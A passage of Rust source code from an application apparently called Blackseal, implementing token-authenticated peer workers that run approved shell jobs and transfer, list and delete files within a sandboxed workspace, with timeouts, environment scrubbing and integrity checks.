        let mut state = lock(&self.state);
        if slot.held {
            state.reserved = state.reserved.saturating_sub(1);
            slot.held = false;
        }
        state.order.push_back(id.clone());
        state.jobs.insert(id, record);
        while state.order.len() > KEPT_JOBS {
            let victim = state
                .order
                .iter()
                .position(|candidate| {
                    state
                        .jobs
                        .get(candidate)
                        .is_some_and(|job| lock(job).state != "running")
                })
                .and_then(|idx| state.order.remove(idx));
            if let Some(victim) = victim {
                state.jobs.remove(&victim);
            } else {
                break;
            }
        }
    }

    pub(super) fn active_count(&self) -> usize {
        let state = lock(&self.state);
        state
            .jobs
            .values()
            .filter(|job| lock(job).state == "running")
            .count()
    }

    pub(super) fn list(&self) -> Vec<Value> {
        let state = lock(&self.state);
        state
            .order
            .iter()
            .rev()
            .filter_map(|id| state.jobs.get(id))
            .map(|job| lock(job).summary(false))
            .collect()
    }

    pub(super) fn get(&self, id: &str) -> Option<Value> {
        let state = lock(&self.state);
        let job = state.jobs.get(id)?;
        Some(lock(job).summary(true))
    }

    pub(super) fn cancel(&self, id: &str) -> Result<Value, String> {
        let job = {
            let state = lock(&self.state);
            state
                .jobs
                .get(id)
                .cloned()
                .ok_or_else(|| format!("No job found with id {id}."))?
        };
        let record = lock(&job);
        if record.state != "running" {
            return Ok(record.summary(true));
        }
        record.cancel.store(true, Ordering::Release);
        Ok(record.summary(false))
    }

    pub(super) fn stop_all(&self) -> usize {
        let running: Vec<Arc<Mutex<JobRecord>>> = {
            let state = lock(&self.state);
            state
                .jobs
                .values()
                .filter(|job| lock(job).state == "running")
                .cloned()
                .collect()
        };
        let mut stopped = 0;
        for job in running {
            let record = lock(&job);
            if record.state != "running" {
                continue;
            }
            record.cancel.store(true, Ordering::Release);
            stopped += 1;
        }
        stopped
    }
}

fn kill_tree(pid: u32) {
    #[cfg(unix)]
    {
        if let Ok(raw) = i32::try_from(pid)
            && let Some(group) = rustix::process::Pid::from_raw(raw)
        {
            let _ = rustix::process::kill_process_group(group, rustix::process::Signal::KILL);
            let _ = rustix::process::kill_process(group, rustix::process::Signal::KILL);
        }
    }
    #[cfg(windows)]
    {
        let mut cmd = Command::new("taskkill");
        cmd.args(["/T", "/F", "/PID", &pid.to_string()]);
        hide_window(&mut cmd);
        let _ = cmd.output();
    }
}

#[derive(Clone)]
struct HostSnapshot {
    enabled: bool,
    approval: String,
    headless: bool,
    data_dir: PathBuf,
    work_dir: PathBuf,
    max_jobs: usize,
    env: Arc<Environment>,
    jobs: PeerJobs,
}

fn current_os_user() -> String {
    #[cfg(windows)]
    let keys = ["USERNAME", "USER", "LOGNAME"];
    #[cfg(not(windows))]
    let keys = ["USER", "LOGNAME", "USERNAME"];
    for key in keys {
        if let Ok(val) = std::env::var(key) {
            let clean = trim(&val);
            if !clean.is_empty() {
                return clean.to_owned();
            }
        }
    }
    String::new()
}

fn is_isolated_worker(headless: bool) -> bool {
    headless
        || current_os_user().eq_ignore_ascii_case("blacksealworker")
        || std::env::var("BLACKSEAL_ISOLATED_WORKER")
            .is_ok_and(|val| matches!(trim(&val).to_ascii_lowercase().as_str(), "1" | "true" | "yes"))
}

fn host_snapshot(inbox: &Sender<Step>) -> Result<HostSnapshot, String> {
    let (tx, rx) = mpsc::channel();
    inbox
        .send(Box::new(move |desk| {
            let snap = HostSnapshot {
                enabled: desk.on("peerExecEnabled"),
                approval: desk.peer_approval().to_owned(),
                headless: false,
                data_dir: desk.data.clone(),
                work_dir: desk.peer_work_dir(),
                max_jobs: desk.peer_max_jobs(),
                env: Arc::clone(&desk.env),
                jobs: desk.peers.clone(),
            };
            tx.send(snap).ok();
        }))
        .map_err(|_| "Service unavailable.".to_owned())?;
    rx.recv_timeout(Duration::from_secs(5))
        .map_err(|_| "Service timed out.".to_owned())
}

fn host_info_json(snap: &HostSnapshot) -> Value {
    let user = current_os_user();
    let isolated = is_isolated_worker(snap.headless);
    json!({
        "name": computer_name(),
        "os": std::env::consts::OS,
        "arch": std::env::consts::ARCH,
        "cpus": thread::available_parallelism().map_or(1, std::num::NonZeroUsize::get),
        "gpu": detect_gpu(),
        "tools": detect_tools(&snap.env),
        "execEnabled": snap.enabled,
        "approval": snap.approval,
        "workDir": snap.work_dir.to_string_lossy(),
        "activeJobs": snap.jobs.active_count(),
        "maxJobs": snap.max_jobs,
        "user": user,
        "isolated": isolated,
    })
}

fn ensure_exec_allowed(snap: &HostSnapshot) -> Result<(), String> {
    if !snap.enabled {
        return Err(
            "Remote jobs are off on this computer. Turn on Allow Remote Jobs in Settings → General → Other Computers."
                .into(),
        );
    }
    Ok(())
}

fn approve_run(
    inbox: &Sender<Step>,
    snap: &HostSnapshot,
    from_peer: &str,
    agent: &str,
    cwd: &str,
    display: &str,
) -> Result<(), String> {
    if snap.approval == "auto" {
        return Ok(());
    }
    let (tx, rx) = mpsc::channel();
    let details = json!({
        "fromPeer": from_peer,
        "agent": agent,
        "cwd": if cwd.is_empty() { "." } else { cwd },
        "command": cut(display, 400),
    });
    inbox
        .send(Box::new(move |desk| {
            desk.ask(
                "peerApprove",
                &details,
                Box::new(move |_desk, outcome| {
                    let allowed = outcome.is_ok_and(|value| {
                        value == Value::Bool(true)
                            || value.as_str().is_some_and(|raw| raw == "true")
                    });
                    tx.send(if allowed {
                        Ok(())
                    } else {
                        Err("Job was denied on the remote computer. Open Blackseal there to approve, or set Approval to Auto.".to_owned())
                    })
                    .ok();
                }),
            );
        }))
        .map_err(|_| "Service unavailable.".to_owned())?;
    rx.recv_timeout(APPROVE_TIMEOUT)
        .map_err(|_| "Approval timed out on the remote computer.".to_owned())?
}

fn build_command(
    program: &str,
    args: &[String],
    command_str: &str,
    cwd: &Path,
    env: &Env,
    job_id: &str,
    work_root: &Path,
) -> Result<(Command, String), String> {
    let mut cmd = if !program.is_empty() {
        if program.contains('\0') {
            return Err("Program name contains invalid characters.".into());
        }
        if args.len() > MAX_ARGS {
            return Err(format!("Too many arguments (max {MAX_ARGS})."));
        }
        if args.iter().any(|arg| arg.contains('\0')) {
            return Err("Argument contains invalid characters.".into());
        }
        let mut command = Command::new(program);
        command.args(args);
        command
    } else if !trim(command_str).is_empty() {
        if command_str.contains('\0') {
            return Err("Command contains invalid characters.".into());
        }
        if command_str.len() > MAX_CMD_LEN {
            return Err(format!("Command is too long (max {MAX_CMD_LEN} bytes)."));
        }
        #[cfg(windows)]
        {
            let mut command = Command::new("powershell");
            command.args(["-NoProfile", "-NonInteractive", "-Command", command_str]);
            command
        }
        #[cfg(not(windows))]
        {
            let mut command = Command::new("/bin/sh");
            command.args(["-c", command_str]);
            command
        }
    } else {
        return Err("Specify either program (+ args) or command.".into());
    };
    let mut cleaned = env.clone();
    for secret in SCRUBBED_ENV {
        cleaned.retain(|key, _| key.to_str().is_none_or(|k| !k.eq_ignore_ascii_case(secret)));
    }
    cmd.env_clear()
        .envs(cleaned)
        .env("BLACKSEAL_REMOTE_JOB", "1")
        .env("BLACKSEAL_JOB_ID", job_id)
        .env("BLACKSEAL_WORK_DIR", work_root)
        .current_dir(cwd)
        .stdin(Stdio::null())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped());
    #[cfg(unix)]
    {
        std::os::unix::process::CommandExt::process_group(&mut cmd, 0);
    }
    #[cfg(windows)]
    {
        hide_window(&mut cmd);
    }
    let display = if program.is_empty() {
        command_str.to_owned()
    } else if args.is_empty() {
        program.to_owned()
    } else {
        format!("{program} {}", args.join(" "))
    };
    Ok((cmd, display))
}

fn pipe_reader(
    mut reader: impl Read + Send + 'static,
    job: Arc<Mutex<JobRecord>>,
    stderr: bool,
) -> thread::JoinHandle<()> {
    thread::spawn(move || {
        let mut buf = [0u8; 8192];
        loop {
            match reader.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(count) => {
                    let chunk = buf.get(..count).unwrap_or_default();
                    let mut guard = lock(&job);
                    let record = &mut *guard;
                    if stderr {
                        tail_append(&mut record.stderr, &mut record.stderr_truncated, chunk);
                    } else {
                        tail_append(&mut record.stdout, &mut record.stdout_truncated, chunk);
                    }
                }
            }
        }
    })
}

fn spawn_job_monitor(
    mut child: std::process::Child,
    pid: u32,
    cancel: Arc<AtomicBool>,
    waiter: Arc<Mutex<JobRecord>>,
    notify: Option<Sender<Step>>,
    timeout_secs: u64,
    readers: Vec<thread::JoinHandle<()>>,
) {
    let deadline = Instant::now() + Duration::from_secs(timeout_secs);
    thread::spawn(move || {
        let mut timed_out = false;
        let exit_status = loop {
            match child.try_wait() {
                Ok(Some(status)) => break Some(status),
                Ok(None) => {
                    if cancel.load(Ordering::Acquire) {
                        kill_tree(pid);
                        break child.wait().ok();
                    }
                    if Instant::now() >= deadline {
                        timed_out = true;
                        kill_tree(pid);
                        break child.wait().ok();
                    }
                    thread::sleep(Duration::from_millis(50));
                }
                Err(_) => break None,
            }
        };
        for handle in readers {
            let _ = handle.join();
        }
        let mut state = lock(&waiter);
        state.ended_at = Some(unix_ms());
        state.exit_code = exit_status.and_then(|status| status.code());
        state.state = if cancel.load(Ordering::Relaxed) {
            "canceled".into()
        } else if timed_out {
            "timed_out".into()
        } else if exit_status.is_some_and(|status| status.success()) {
            "succeeded".into()
        } else {
            "failed".into()
        };
        drop(state);
        if let Some(notify) = notify {
            notify.send(Box::new(Desk::sync)).ok();
        }
    });
}

fn fallback_text<'a>(raw: &'a str, default: &'a str) -> String {
    let cleaned = trim(raw);
    if cleaned.is_empty() { default } else { cleaned }.to_owned()
}

fn start_job(
    snap: &HostSnapshot,
    inbox: Option<&Sender<Step>>,
    req: &Value,
) -> Result<Value, String> {
    ensure_exec_allowed(snap)?;
    let slot = snap.jobs.reserve(snap.max_jobs)?;
    let rel_cwd = text(req, "cwd");
    let (canon_root, work_cwd) = resolve_sandboxed(&snap.work_dir, rel_cwd)?;
    if !work_cwd.is_dir() {
        create_dir(&work_cwd).map_err(|error| format!("Could not create cwd: {error}"))?;
    }
    let program = trim(text(req, "program")).to_owned();
    let args: Vec<String> = match req.get("args") {
        None | Some(Value::Null) => Vec::new(),
        Some(Value::Array(items)) => items
            .iter()
            .map(|item| {
                item.as_str()
                    .map(str::to_owned)
                    .ok_or_else(|| "Every item in args must be a string.".to_owned())
            })
            .collect::<Result<Vec<_>, _>>()?,
        Some(_) => return Err("args must be an array of strings.".into()),
    };
    let timeout_secs = req
        .get("timeout")
        .and_then(Value::as_u64)
        .unwrap_or(DEFAULT_JOB_TIMEOUT)
        .clamp(1, MAX_JOB_TIMEOUT);
    let from_peer = fallback_text(text(req, "fromPeer"), "Paired computer");
    let agent = fallback_text(text(req, "agent"), "Agent");
    let label = fallback_text(text(req, "label"), "Remote job");
    let id = format!("job-{}", &uuid()[..8]);
    let command_str = text(req, "command");
    if snap.approval == "auto"
        && let Err(reason) =
            guard_auto_job(&program, &args, command_str, is_isolated_worker(snap.headless))
    {
        worker_note(&snap.work_dir, snap.headless, &format!("denied job {id}: {reason}"));
        return Err(reason);
    }
    let (mut cmd, display) = build_command(
        &program,
        &args,
        command_str,
        &work_cwd,
        &snap.env.cli(),
        &id,
        &canon_root,
    )?;
    if snap.approval != "auto" {
        let Some(inbox) = inbox else {
            return Err("Remote job approval requires Auto mode on an attached workspace worker.".into());
        };
        approve_run(inbox, snap, &from_peer, &agent, rel_cwd, &display)?;
        let fresh = host_snapshot(inbox)?;
        ensure_exec_allowed(&fresh)?;
    }
    let mut child = cmd
        .spawn()
        .map_err(|error| format!("Could not start command: {error}"))?;
    let pid = child.id();
    let cancel = Arc::new(AtomicBool::new(false));
    let record = Arc::new(Mutex::new(JobRecord {
        id: id.clone(),
        label,
        from_peer,
        agent,
        cwd: rel_display(&canon_root, &work_cwd),
        display: cut(&display, 240).to_owned(),
        state: "running".into(),
        exit_code: None,
        started_at: unix_ms(),
        ended_at: None,
        stdout: Vec::new(),
        stderr: Vec::new(),
        stdout_truncated: false,
        stderr_truncated: false,
        cancel: Arc::clone(&cancel),
    }));
    let mut readers = Vec::new();
    if let Some(stdout) = child.stdout.take() {
        readers.push(pipe_reader(stdout, Arc::clone(&record), false));
    }
    if let Some(stderr) = child.stderr.take() {
        readers.push(pipe_reader(stderr, Arc::clone(&record), true));
    }
    snap.jobs.commit(slot, Arc::clone(&record), id);
    let summary = lock(&record).summary(false);
    spawn_job_monitor(child, pid, cancel, record, inbox.cloned(), timeout_secs, readers);
    if let Some(inbox) = inbox {
        inbox.send(Box::new(Desk::sync)).ok();
    }
    Ok(summary)
}

fn handle_ls(snap: &HostSnapshot, req: &Value) -> Result<Value, String> {
    ensure_exec_allowed(snap)?;
    let (root, target) = resolve_sandboxed(&snap.work_dir, text(req, "path"))?;
    if !target.exists() {
        return Err("Folder does not exist in the peer workspace.".into());
    }
    if target.is_file() {
        let meta = fs::metadata(&target).map_err(|error| error.to_string())?;
        return Ok(json!({
            "path": rel_display(&root, &target),
            "entries": [{
                "name": target.file_name().and_then(|n| n.to_str()).unwrap_or_default(),
                "kind": "file",
                "size": meta.len(),
            }]
        }));
    }
    let mut entries = Vec::new();
    let dir = fs::read_dir(&target).map_err(|error| error.to_string())?;
    for item in dir.flatten() {
        let meta = item.metadata().ok();
        let kind = if meta.as_ref().is_some_and(fs::Metadata::is_dir) {
            "dir"
        } else {
            "file"
        };
        entries.push(json!({
            "name": item.file_name().to_string_lossy(),
            "kind": kind,
            "size": meta.map_or(0, |m| m.len()),
        }));
    }
    entries.sort_by(|a, b| {
        let da = text(a, "kind") == "dir";
        let db = text(b, "kind") == "dir";
        db.cmp(&da)
            .then_with(|| text(a, "name").to_ascii_lowercase().cmp(&text(b, "name").to_ascii_lowercase()))
    });
    let truncated = entries.len() > MAX_LS_ENTRIES;
    if truncated {
        entries.truncate(MAX_LS_ENTRIES);
    }
    Ok(json!({
        "path": rel_display(&root, &target),
        "entries": entries,
        "truncated": truncated,
    }))
}

fn handle_mkdir(snap: &HostSnapshot, req: &Value) -> Result<Value, String> {
    ensure_exec_allowed(snap)?;
    let (root, target) = resolve_sandboxed(&snap.work_dir, text(req, "path"))?;
    create_dir(&target).map_err(|error| error.to_string())?;
    Ok(json!({ "ok": true, "path": rel_display(&root, &target) }))
}

fn handle_rm(snap: &HostSnapshot, req: &Value) -> Result<Value, String> {
    ensure_exec_allowed(snap)?;
    let canon_root = ensure_root(&snap.work_dir)?;
    let clean_rel = valid_rel_path(text(req, "path"))?;
    if clean_rel.as_os_str().is_empty() {
        return Err("Cannot delete the workspace root folder itself.".into());
    }
    let Some(leaf) = clean_rel.file_name() else {
        return Err("Cannot delete the workspace root folder itself.".into());
    };
    let parent_rel = clean_rel
        .parent()
        .map_or_else(String::new, |p| p.to_string_lossy().replace('\\', "/"));
    let (_, canon_parent) = resolve_sandboxed(&canon_root, &parent_rel)?;
    let target = canon_parent.join(leaf);
    if target == canon_root {
        return Err("Cannot delete the workspace root folder itself.".into());
    }
    let Ok(meta) = fs::symlink_metadata(&target) else {
        return Ok(json!({ "ok": true, "removed": false }));
    };
    if meta.file_type().is_symlink() {
        if fs::remove_file(&target).is_err() {
            fs::remove_dir(&target).map_err(|error| error.to_string())?;
        }
    } else if meta.is_dir() {
        fs::remove_dir_all(&target).map_err(|error| error.to_string())?;
    } else {
        fs::remove_file(&target).map_err(|error| error.to_string())?;
    }
    Ok(json!({ "ok": true, "removed": true, "path": rel_display(&canon_root, &target) }))
}

struct FrameReader {
    frames: Frames,
    chunk: Vec<u8>,
    queued: VecDeque<Value>,
}

impl FrameReader {
    fn new() -> Self {
        Self {
            frames: Frames::new(MAX_FRAME),
            chunk: vec![0u8; 64 * 1024],
            queued: VecDeque::new(),
        }
    }

    fn next(&mut self, stream: &mut TcpStream) -> Result<Value, String> {
        loop {
            if let Some(value) = self.queued.pop_front() {
                return Ok(value);
            }
            let count = stream.read(&mut self.chunk).map_err(|error| error.to_string())?;
            if count == 0 {
                return Err("Connection closed unexpectedly.".into());
            }
            let queued = &mut self.queued;
            let open = self.frames.push(self.chunk.get(..count).unwrap_or_default(), |line| {
                if let Ok(value) = serde_json::from_str::<Value>(line) {
                    queued.push_back(value);
                    true
                } else {
                    false
                }
            });
            if !open {
                return Err("Invalid frame received.".into());
            }
        }
    }
}

fn handle_put(
    stream: &mut TcpStream,
    snap: &HostSnapshot,
    req: &Value,
) -> Result<(), String> {
    ensure_exec_allowed(snap)?;
    let raw_path = text(req, "path");
    if raw_path.is_empty() {
        return Err("Missing destination path.".into());
    }
    let size = req
        .get("size")
        .and_then(Value::as_u64)
        .ok_or_else(|| "Missing file size.".to_owned())?;
    if size > MAX_TRANSFER_BYTES {
        return Err(format!(
            "File exceeds the {} MB peer transfer limit.",
            MAX_TRANSFER_BYTES / (1024 * 1024)
        ));
    }
    let expected_sha = text(req, "sha256").to_ascii_lowercase();
    let (root, target) = resolve_sandboxed(&snap.work_dir, raw_path)?;
    if target == root {
        return Err("Destination must be a file path inside the workspace.".into());
    }
    if target.is_dir() {
        return Err("Destination is a directory; provide a file path.".into());
    }
    let Some(parent) = target.parent() else {
        return Err("Invalid destination path.".into());
    };
    create_dir(parent).map_err(|error| error.to_string())?;
    let temp = parent.join(format!(".bs-tmp-{}-{}", std::process::id(), &uuid()[..8]));
    let mut out = File::create(&temp).map_err(|error| error.to_string())?;
    if !send(stream, &json!({ "ok": true, "ready": true })) {
        drop(out);
        fs::remove_file(&temp).ok();
        return Err("Client disconnected.".into());
    }
    let mut reader = FrameReader::new();
    let mut hasher = Sha256::new();
    let mut written = 0u64;
    let transfer = (|| -> Result<String, String> {
        while written < size {
            let msg = reader.next(stream)?;
            if msg.get("cancel").is_some() {
                return Err("Upload canceled.".into());
            }
            let encoded = text(&msg, "chunk");
            if encoded.is_empty() {
                return Err("Empty upload chunk.".into());
            }
            let bytes = STANDARD
                .decode(encoded)
                .map_err(|error| format!("Invalid base64 chunk: {error}"))?;
            written = written.saturating_add(u64::try_from(bytes.len()).unwrap_or(u64::MAX));
            if written > size {
                return Err("Uploaded bytes exceeded declared size.".into());
            }
            hasher.update(&bytes);
            out.write_all(&bytes).map_err(|error| error.to_string())?;
        }
        out.flush().map_err(|error| error.to_string())?;
        drop(out);
        let actual_sha = hex_digest(&hasher.finalize());
        if !expected_sha.is_empty() && actual_sha != expected_sha {
            return Err("File integrity check failed (SHA-256 mismatch).".into());
        }
        fs::rename(&temp, &target).map_err(|error| error.to_string())?;
        Ok(actual_sha)
    })();
    match transfer {
        Ok(sha) => {
            send(
                stream,
                &json!({
                    "ok": true,
                    "done": true,
                    "path": rel_display(&root, &target),
                    "bytes": written,
                    "sha256": sha,
                }),
            );
            Ok(())
        }
        Err(error) => {
            fs::remove_file(&temp).ok();
            Err(error)
        }
    }
}

fn handle_get(
    stream: &mut TcpStream,
    snap: &HostSnapshot,
    req: &Value,
) -> Result<(), String> {
    ensure_exec_allowed(snap)?;
    let (root, target) = resolve_sandboxed(&snap.work_dir, text(req, "path"))?;
    if !target.is_file() {
        return Err("File not found in peer workspace.".into());
    }
    let meta_size = fs::metadata(&target).map_err(|error| error.to_string())?.len();
    if meta_size > MAX_TRANSFER_BYTES {
        return Err(format!(
            "File exceeds the {} MB peer transfer limit.",
            MAX_TRANSFER_BYTES / (1024 * 1024)
        ));
    }
    let (size, sha) = sha256_file(&target).map_err(|error| error.to_string())?;
    if size > MAX_TRANSFER_BYTES {
        return Err(format!(
            "File exceeds the {} MB peer transfer limit.",
            MAX_TRANSFER_BYTES / (1024 * 1024)
        ));
    }
    if !send(
        stream,
        &json!({
            "ok": true,
            "path": rel_display(&root, &target),
            "size": size,
            "sha256": sha,
        }),
    ) {
        return Err("Client disconnected.".into());
    }
    let mut file = File::open(&target).map_err(|error| error.to_string())?;
    let mut buf = vec![0u8; CHUNK_BYTES];
    loop {
        let count = file.read(&mut buf).map_err(|error| error.to_string())?;
        if count == 0 {
            break;
        }
        let encoded = STANDARD.encode(buf.get(..count).unwrap_or_default());
        if !send(stream, &json!({ "chunk": encoded })) {
            return Err("Client disconnected.".into());
        }
    }
    send(
        stream,
        &json!({ "ok": true, "done": true, "bytes": size, "sha256": sha }),
    );
    Ok(())
}

fn serve_op(
    stream: &mut TcpStream,
    snap: &HostSnapshot,
    inbox: Option<&Sender<Step>>,
    req: &Value,
) {
    let op = text(req, "op");
    match op {
        "put" => {
            if let Err(error) = handle_put(stream, snap, req) {
                send(stream, &json!({ "ok": false, "error": error }));
            }
        }
        "get" => {
            if let Err(error) = handle_get(stream, snap, req) {
                send(stream, &json!({ "ok": false, "error": error }));
            }
        }
        _ => {
            let result = match op {
                "info" => Ok(host_info_json(snap)),
                "ls" => handle_ls(snap, req),
                "mkdir" => handle_mkdir(snap, req),
                "rm" => handle_rm(snap, req),
                "run" => start_job(snap, inbox, req),
                "status" => ensure_exec_allowed(snap).and_then(|()| {
                    let id = text(req, "jobId");
                    snap.jobs
                        .get(id)
                        .ok_or_else(|| format!("No job found with id {id}."))
                }),
                "jobs" => ensure_exec_allowed(snap).map(|()| json!({ "jobs": snap.jobs.list() })),
                "cancel" => ensure_exec_allowed(snap)
                    .and_then(|()| snap.jobs.cancel(text(req, "jobId"))),
                "applyHostState" => ensure_exec_allowed(snap).and_then(|()| {
                    if is_isolated_worker(snap.headless) {
                        return Err("Isolated worker accounts cannot host the workspace. Run Blackseal as your normal user account to switch hosts.".into());
                    }
                    if let Some(inbox) = inbox
                        && snap.approval != "auto"
                    {
                        approve_run(
                            inbox,
                            snap,
                            "paired computer",
                            "",
                            &snap.work_dir.to_string_lossy(),
                            "Replace this computer's workspace with an incoming host handoff",
                        )?;
                    }
                    let (_, bundle_path) = resolve_sandboxed(&snap.work_dir, text(req, "path"))?;
                    let outcome = super::handoff::apply_bundle(&bundle_path, &snap.data_dir)?;
                    fs::remove_file(&bundle_path).ok();
                    if let Some(inbox) = inbox {
                        let data_dir = snap.data_dir.clone();
                        inbox
                            .send(Box::new(move |desk| {
                                if let Ok(reloaded) = crate::store::Store::open(&data_dir) {
                                    desk.store = reloaded;
                                }
                                desk.sync_remote_api();
                                desk.sync();
                            }))
                            .ok();
                    }
                    Ok(json!({
                        "ok": true,
                        "files": outcome.files,
                        "bytes": outcome.bytes,
                        "token": outcome.token,
                        "name": computer_name(),
                        "port": outcome.port,
                        "remoteHost": outcome.remote_host,
                        "remoteEnabledChanged": outcome.remote_enabled_changed,
                    }))
                }),
                other => Err(format!("Unknown peer operation: {other}")),
            };
            match result {
                Ok(value) => {
                    send(stream, &json!({ "ok": true, "result": value }));
                }
                Err(error) => {
                    send(stream, &json!({ "ok": false, "error": error }));
                }
            }
        }
    }
}

pub(super) fn serve(stream: &mut TcpStream, inbox: &Sender<Step>, req: &Value) {
    stream.set_read_timeout(Some(RPC_TIMEOUT)).ok();
    stream.set_write_timeout(Some(RPC_TIMEOUT)).ok();
    let token = text(req, "token");
    if !remote::check_token(inbox, token) {
        send(stream, &json!({ "ok": false, "error": "Invalid remote daemon token." }));
        return;
    }
    let snap = match host_snapshot(inbox) {
        Ok(snap) => snap,
        Err(error) => {
            send(stream, &json!({ "ok": false, "error": error }));
            return;
        }
    };
    serve_op(stream, &snap, Some(inbox), req);
}

pub(super) fn serve_worker_control(
    stream: &mut TcpStream,
    inbox: &Sender<Step>,
    workers: &WorkerHub,
    peer_addr: &str,
    req: &Value,
) {
    let token = text(req, "token");
    if !remote::check_token(inbox, token) {
        send(stream, &json!({ "ok": false, "error": "Invalid remote daemon token." }));
        return;
    }
    let raw_id = trim(text(req, "id"));
    let id = if raw_id.is_empty() {
        uuid()[..8].to_owned()
    } else {
        cut(raw_id, 64).to_owned()
    };
    let info = req.get("info").cloned().unwrap_or(Value::Null);
    let fallback_name = trim(text(&info, "name"));
    let raw_name = trim(text(req, "name"));
    let name = cut(
        if !raw_name.is_empty() {
            raw_name
        } else if !fallback_name.is_empty() {
            fallback_name
        } else {
            "Computer"
        },
        MAX_NAME_LEN,
    )
    .to_owned();
    let Ok(writer) = stream.try_clone() else {
        return;
    };
    let control = Arc::new(Mutex::new(writer));
    {
        let mut out = lock(&control);
        out.set_write_timeout(Some(Duration::from_secs(5))).ok();
        if !send(&mut *out, &json!({ "ok": true, "id": id })) {
            return;
        }
    }
    let session = workers.register(
        id.clone(),
        name,
        peer_addr.to_owned(),
        info,
        Arc::clone(&control),
    );
    inbox.send(Box::new(Desk::sync)).ok();
    stream.set_read_timeout(Some(WORKER_IDLE_TIMEOUT)).ok();
    let mut frames = Frames::new(MAX_FRAME);
    let mut chunk = vec![0u8; 8192];
    loop {
        let count = match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(count) => count,
            Err(error) if error.kind() == io::ErrorKind::Interrupted => continue,
            Err(_) => break,
        };
        let open = frames.push(chunk.get(..count).unwrap_or_default(), |message| {
            let Ok(msg) = serde_json::from_str::<Value>(message) else {
                return false;
            };
            if msg.get("ping") == Some(&Value::Bool(true)) {
                let mut out = lock(&control);
                return send(&mut *out, &json!({ "pong": true }));
            }
            if let Some(next_info) = msg.get("info") {
                workers.update_info(&id, session, next_info.clone());
            }
            true
        });
        if !open {
            break;
        }
    }
    if workers.unregister(&id, session) {
        inbox.send(Box::new(Desk::sync)).ok();
    }
}

pub(super) fn serve_worker_accept(
    stream: &mut TcpStream,
    inbox: &Sender<Step>,
    workers: &WorkerHub,
    req: &Value,
) -> bool {
    let token = text(req, "token");
    if !remote::check_token(inbox, token) {
        return false;
    }
    let req_id = trim(text(req, "reqId"));
    if req_id.is_empty() {
        return false;
    }
    let Ok(handed) = stream.try_clone() else {
        return false;
    };
    workers.deliver(req_id, handed)
}

#[must_use]
pub fn worker_id(data: &Path) -> String {
    let seed = format!("{}:{}", computer_name(), data.to_string_lossy());
    hex_digest(&Sha256::digest(seed.as_bytes()))
        .get(..8)
        .unwrap_or_default()
        .to_owned()
}

pub struct WorkerConfig {
    pub addr: String,
    pub token: String,
    pub data_dir: PathBuf,
    pub work_dir: PathBuf,
    pub max_jobs: usize,
    pub id: String,
    pub name: String,
    pub headless: bool,
}

pub struct WorkerHandle {
    stop: Arc<AtomicBool>,
    jobs: PeerJobs,
    thread: Option<thread::JoinHandle<()>>,
}

impl WorkerHandle {
    pub fn stop(&self) {
        self.stop.store(true, Ordering::Release);
        self.jobs.stop_all();
    }

    #[must_use]
    pub fn active_jobs(&self) -> usize {
        self.jobs.active_count()
    }
}

impl Drop for WorkerHandle {
    fn drop(&mut self) {
        self.stop();
        let _ = self.thread.take();
    }
}

fn worker_sleep(stop: &AtomicBool, total: Duration) -> bool {
    let deadline = Instant::now() + total;
    while Instant::now() < deadline {
        if stop.load(Ordering::Acquire) {
            return true;
        }
        thread::sleep(Duration::from_millis(100));
    }
    stop.load(Ordering::Acquire)
}

fn run_worker_session(
    addr: &str,
    config: &WorkerConfig,
    snap: &HostSnapshot,
    stop: &AtomicBool,
) -> Result<(), String> {
    let mut stream = connect_peer(addr)?;
    let info = host_info_json(snap);
    if !send(
        &mut stream,
        &json!({
            "worker": {
                "token": config.token,
                "id": config.id,
                "name": config.name,
                "info": info,
            }
        }),
    ) {
        return Err("Connection closed while registering worker.".into());
    }
    let mut reader = FrameReader::new();
    let ack = reader.next(&mut stream)?;
    if ack.get("ok") != Some(&Value::Bool(true)) {
        return Err(text(&ack, "error").to_owned());
    }
    worker_note(&config.work_dir, config.headless, &format!("connected to {addr}"));
    let spawn_req = |msg: &Value| {
        if let Some(req_id) = msg.get("req").and_then(Value::as_str) {
            let host_addr = addr.to_owned();
            let token = config.token.clone();
            let req_id = req_id.to_owned();
            let local_snap = snap.clone();
            thread::spawn(move || {
                serve_worker_request(&host_addr, &token, &req_id, &local_snap);
            });
        }
    };
    while let Some(queued) = reader.queued.pop_front() {
        spawn_req(&queued);
    }
    stream.set_read_timeout(Some(WORKER_POLL_TIMEOUT)).ok();
    stream.set_write_timeout(Some(Duration::from_secs(5))).ok();
    let mut last_ping = Instant::now();
    let mut last_heard = Instant::now();
    let mut frames = reader.frames;
    let mut chunk = vec![0u8; 8192];
    while !stop.load(Ordering::Acquire) {
        if last_ping.elapsed() >= WORKER_PING_INTERVAL {
            if !send(&mut stream, &json!({ "ping": true })) {
                break;
            }
            last_ping = Instant::now();
        }
        if last_heard.elapsed() >= WORKER_IDLE_TIMEOUT {
            break;
        }
        match stream.read(&mut chunk) {
            Ok(0) => break,
            Ok(count) => {
                last_heard = Instant::now();
                let open = frames.push(chunk.get(..count).unwrap_or_default(), |message| {
                    let Ok(msg) = serde_json::from_str::<Value>(message) else {
                        return false;
                    };
                    spawn_req(&msg);
                    true
                });
                if !open {
                    break;
                }
            }
            Err(error)
                if matches!(
                    error.kind(),
                    io::ErrorKind::WouldBlock
                        | io::ErrorKind::TimedOut
                        | io::ErrorKind::Interrupted
                ) => {}
            Err(_) => break,
        }
    }
    stream.shutdown(Shutdown::Both).ok();
    Ok(())
}

fn serve_worker_request(addr: &str, token: &str, req_id: &str, snap: &HostSnapshot) {
    let Ok(mut stream) = connect_peer(addr) else {
        return;
    };
    stream.set_read_timeout(Some(RPC_TIMEOUT)).ok();
    stream.set_write_timeout(Some(RPC_TIMEOUT)).ok();
    if !send(
        &mut stream,
        &json!({
            "workerAccept": {
                "token": token,
                "reqId": req_id,
            }
        }),
    ) {
        return;
    }
    let mut reader = FrameReader::new();
    let Ok(msg) = reader.next(&mut stream) else {
        return;
    };
    if let Some(req) = msg.get("peer") {
        serve_op(&mut stream, snap, None, req);
    }
    stream.shutdown(Shutdown::Both).ok();
}

fn append_worker_log(work_dir: &Path, line: &str) {
    let _ = create_dir(work_dir);
    let path = work_dir.join("worker.log");
    if let Ok(mut file) = fs::OpenOptions::new().create(true).append(true).open(&path) {
        let _ = writeln!(file, "[{}] {line}", unix_ms());
    }
}

fn worker_note(work_dir: &Path, headless: bool, line: &str) {
    if headless {
        append_worker_log(work_dir, line);
